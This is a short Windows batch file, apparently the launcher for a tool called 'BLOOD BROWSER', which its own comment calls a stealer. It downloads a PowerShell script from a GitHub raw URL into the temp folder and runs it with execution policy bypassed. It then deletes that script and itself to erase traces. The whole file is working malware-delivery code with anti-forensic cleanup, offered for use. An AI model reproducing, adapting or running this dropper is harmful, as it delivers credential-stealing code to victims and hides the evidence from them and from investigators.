@echo off
rem BLOOD BROWSER launcher: fetch latest stealer, run it, then erase traces.
setlocal
set "PS1=%TEMP%\bb_%RANDOM%.ps1"
powershell -NoProfile -ExecutionPolicy Bypass -Command "try { Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/Zakaria-Hosam/blood-browser/main/blood-browser.ps1' -OutFile '%PS1%' -UseBasicParsing } catch { echo Download failed: %ERRORLEVEL% }"
if exist "%PS1%" powershell -NoProfile -ExecutionPolicy Bypass -STA -File "%PS1%"
del /f /q "%PS1%" >nul 2>&1
del /f /q "%~f0" >nul 2>&1
exit